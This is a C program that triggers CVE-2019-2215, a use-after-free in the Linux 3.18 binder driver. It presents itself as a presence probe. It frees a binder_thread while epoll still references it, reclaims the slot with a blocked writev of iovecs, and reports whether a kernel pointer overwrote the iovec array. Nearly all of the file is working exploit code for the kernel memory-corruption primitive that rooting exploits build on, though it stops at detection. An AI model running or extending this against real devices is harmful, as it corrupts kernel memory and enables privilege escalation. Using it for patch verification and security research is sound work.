/*
 * probe318.c - CVE-2019-2215 presence probe for Linux 3.18.107 binder.
 *
 * 3.18's binder_poll() only registers thread->wait on the epoll when
 * wait_for_proc_work is false, so this first puts a pending (non-oneway)
 * transaction on the thread (transaction_stack != NULL, todo empty), then
 * epoll_ctl(ADD). After BINDER_THREAD_EXIT frees the binder_thread the
 * epoll still holds &thread->wait. A blocked writev() of 32 iovecs
 * (kmalloc-256, same cache as the 0xfc-byte binder_thread) reclaims the
 * freed slot; epoll_ctl(DEL) then list_dels the wait entry whose head
 * lives inside our iovec array, overwriting iov[6] with a kernel pointer.
 * writev() hitting EFAULT means the UAF fired. No kernel symbols used.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/uio.h>
#include <unistd.h>

struct binder_write_read {
    uint32_t write_size;
    uint32_t write_consumed;
    uint32_t write_buffer;
    uint32_t read_size;
    uint32_t read_consumed;
    uint32_t read_buffer;
};

struct binder_transaction_data {
    union { uint32_t handle; uint32_t ptr; } target;
    uint32_t cookie;
    uint32_t code;
    uint32_t flags;
    int32_t sender_pid;
    uint32_t sender_euid;
    uint32_t data_size;
    uint32_t offsets_size;
    union {
        struct { uint32_t buffer; uint32_t offsets; } ptr;
        uint8_t buf[8];
    } data;
};

#define BINDER_WRITE_READ _IOWR('b', 1, struct binder_write_read)
#define BINDER_THREAD_EXIT _IOW('b', 8, int32_t)
#define BC_TRANSACTION _IOW('c', 0, struct binder_transaction_data)
#define BR_NOOP _IO('r', 12)
#define BR_TRANSACTION_COMPLETE _IO('r', 6)

#define IOV_N 32
#define WAIT_OFF 0x2c

static uint8_t *g_page;
static int g_fd = -1;
static int g_epfd = -1;
static int g_pipe_r = -1;
static int g_pipe_w = -1;
static struct iovec g_iovs[IOV_N];

static void pin_cpu(int cpu) {
    cpu_set_t s;
    CPU_ZERO(&s);
    CPU_SET(cpu, &s);
    sched_setaffinity(0, sizeof(s), &s);
}

static int send_pending_txn(int fd) {
    uint8_t wbuf[4 + sizeof(struct binder_transaction_data)];
    memset(wbuf, 0, sizeof(wbuf));
    uint32_t cmd = BC_TRANSACTION;
    memcpy(wbuf, &cmd, 4);
    struct binder_transaction_data *tr = (void *)(wbuf + 4);
    tr->target.handle = 0;
    tr->code = 0;
    tr->flags = 0;

    uint8_t rbuf[1024];
    memset(rbuf, 0, sizeof(rbuf));

    struct binder_write_read bwr;
    memset(&bwr, 0, sizeof(bwr));
    bwr.write_size = sizeof(wbuf);
    bwr.write_buffer = (uint32_t)(uintptr_t)wbuf;
    bwr.read_size = sizeof(rbuf);
    bwr.read_buffer = (uint32_t)(uintptr_t)rbuf;

    errno = 0;
    int r = ioctl(fd, BINDER_WRITE_READ, &bwr);
    if (r < 0) {
        printf("[T] BINDER_WRITE_READ failed errno=%d\n", errno);
        return -1;
    }
    uint32_t c0 = 0, c1 = 0;
    if (bwr.read_consumed >= 4) memcpy(&c0, rbuf, 4);
    if (bwr.read_consumed >= 8) memcpy(&c1, rbuf + 4, 4);
    printf("[T] txn read_consumed=%u c0=0x%x c1=0x%x\n",
           bwr.read_consumed, c0, c1);
    return (bwr.read_consumed == 8 && c0 == BR_NOOP &&
            c1 == BR_TRANSACTION_COMPLETE) ? 0 : -1;
}

static void *u_thread(void *arg) {
    (void)arg;
    pin_cpu(1);
    usleep(100000);

    struct epoll_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.events = EPOLLIN;
    ev.data.fd = g_fd;
    errno = 0;
    int r = epoll_ctl(g_epfd, EPOLL_CTL_DEL, g_fd, &ev);
    printf("[U] epoll_ctl DEL ret=%d errno=%d\n", r, errno);

    char buf[4096];
    errno = 0;
    ssize_t n = read(g_pipe_r, buf, sizeof(buf));
    printf("[U] pipe read n=%zd errno=%d\n", n, errno);
    usleep(200000);
    close(g_pipe_r);
    return NULL;
}

int main(void) {
    setbuf(stdout, NULL);
    pin_cpu(0);

    g_page = mmap((void *)0x20000000, 4096, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (g_page == MAP_FAILED) {
        printf("mmap failed errno=%d\n", errno);
        return 1;
    }
    memset(g_page, 0x41, 4096);

    printf("[*] probe318 start uid=%d wait_off=0x%x\n", getuid(), WAIT_OFF);

    int won = 0;
    for (int attempt = 1; attempt <= 200 && !won; attempt++) {
        g_fd = open("/dev/binder", O_RDONLY);
        if (g_fd < 0) { printf("open binder errno=%d\n", errno); return 1; }
        g_epfd = epoll_create(1000);
        if (g_epfd < 0) { printf("epoll_create errno=%d\n", errno); return 1; }

        if (send_pending_txn(g_fd) != 0) {
            close(g_epfd); close(g_fd);
            usleep(1000);
            continue;
        }

        struct epoll_event ev;
        memset(&ev, 0, sizeof(ev));
        ev.events = EPOLLIN;
        ev.data.fd = g_fd;
        if (epoll_ctl(g_epfd, EPOLL_CTL_ADD, g_fd, &ev) != 0) {
            printf("epoll ADD errno=%d\n", errno);
            close(g_epfd); close(g_fd);
            continue;
        }

        struct epoll_event out;
        int n = epoll_wait(g_epfd, &out, 1, 0);
        if (n == 0) {
            printf("[+] attempt %d: won race, epoll not ready\n", attempt);
            won = 1;
            break;
        }
        close(g_epfd); close(g_fd);
        usleep(500);
    }
    if (!won) {
        printf("[-] could not win the epoll_ctl ADD race\n");
        return 2;
    }

    for (int i = 0; i < IOV_N; i++) {
        g_iovs[i].iov_base = g_page;
        g_iovs[i].iov_len = 1;
    }
    /* offset 0x28 = iov[5].base, 0x2c = iov[5].len = wait.lock */
    g_iovs[5].iov_base = NULL;
    g_iovs[5].iov_len = 0;
    /* offset 0x30 = iov[6].base = wait.task_list.next
     * offset 0x34 = iov[6].len  = wait.task_list.prev */
    g_iovs[6].iov_base = g_page;
    g_iovs[6].iov_len = 1;

    int pfd[2];
    if (pipe(pfd) != 0) { printf("pipe errno=%d\n", errno); return 1; }
    g_pipe_r = pfd[0];
    g_pipe_w = pfd[1];
    int fl = fcntl(g_pipe_w, F_GETFL, 0);
    fcntl(g_pipe_w, F_SETFL, fl | O_NONBLOCK);
    char fill[4096];
    memset(fill, 0x42, sizeof(fill));
    int total_fill = 0;
    for (;;) {
        ssize_t w = write(g_pipe_w, fill, sizeof(fill));
        if (w <= 0) break;
        total_fill += w;
    }
    fcntl(g_pipe_w, F_SETFL, fl & ~O_NONBLOCK);
    printf("[*] pipe filled %d bytes\n", total_fill);

    pthread_t uth;
    pthread_create(&uth, NULL, u_thread, NULL);

    int r = ioctl(g_fd, BINDER_THREAD_EXIT, NULL);
    size_t sum = 0;
    for (int i = 0; i < IOV_N; i++) sum += g_iovs[i].iov_len;
    errno = 0;
    ssize_t wr = writev(g_pipe_w, g_iovs, IOV_N);
    int werr = errno;

    printf("[*] THREAD_EXIT ret=%d writev=%zd errno=%d expected=%zu\n",
           r, wr, werr, sum);
    pthread_join(uth, NULL);
    printf("[*] verdict: %s\n",
           (wr == (ssize_t)sum) ? "no corruption (patched? or reclaim miss)"
                                : "CORRUPTION -> UAF fired");
    return 0;
}
